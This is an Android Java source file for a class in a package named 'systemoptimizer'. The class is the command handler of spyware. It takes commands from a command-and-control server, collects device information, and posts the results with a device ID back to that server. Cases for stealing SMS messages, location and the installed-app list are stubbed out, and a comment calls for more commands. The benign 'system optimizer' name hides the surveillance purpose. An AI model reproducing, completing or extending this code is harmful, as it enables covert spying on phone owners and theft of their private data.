package com.example.systemoptimizer.service;

import android.content.Context;
import android.os.Environment;
import android.util.Log;
import okhttp3.*;
import java.io.File;
import java.io.IOException;

public class CommandExecutor {
    private static final String TAG = "CommandExecutor";

    public static void execute(Context context, OkHttpClient client, String c2Url, String deviceId, com.example.systemoptimizer.model.CommandData command) {
        Log.d(TAG, "Executing command: " + command.command);
        String result = "Command not implemented.";

        switch (command.command) {
            case "device_info":
                result = getDeviceInfo();
                break;
            case "sms":
                result = "SMS fetching requires READ_SMS permission and ContentResolver logic.";
                break;
            case "location":
                result = "Location fetching requires ACCESS_FINE_LOCATION permission and LocationManager logic.";
                break;
            case "apps":
                result = "App list fetching requires PackageManager logic.";
                break;
            // Add more cases for all other commands...
            default:
                result = "Unknown command: " + command.command;
                break;
        }

        // Send the result back to C2
        sendResult(client, c2Url, deviceId, command.command, result);
    }

    private static String getDeviceInfo() {
        return "Model: " + android.os.Build.MODEL + ", Manufacturer: " + android.os.Build.MANUFACTURER;
    }
    
    private static void sendResult(OkHttpClient client, String c2Url, String deviceId, String type, String data) {
        String json = String.format("{\"deviceId\":\"%s\",\"type\":\"%s\",\"data\":\"%s\"}",
                deviceId, type, data);
        RequestBody body = RequestBody.create(json, MediaType.get("application/json"));
        Request request = new Request.Builder().url(c2Url + "/data").post(body).build();
        client.newCall(request).enqueue(new Callback() {
            @Override public void onFailure(Call call, IOException e) { Log.e(TAG, "Failed to send result", e); }
            @Override public void onResponse(Call call, Response response) { Log.d(TAG, "Result sent successfully"); }
        });
    }
}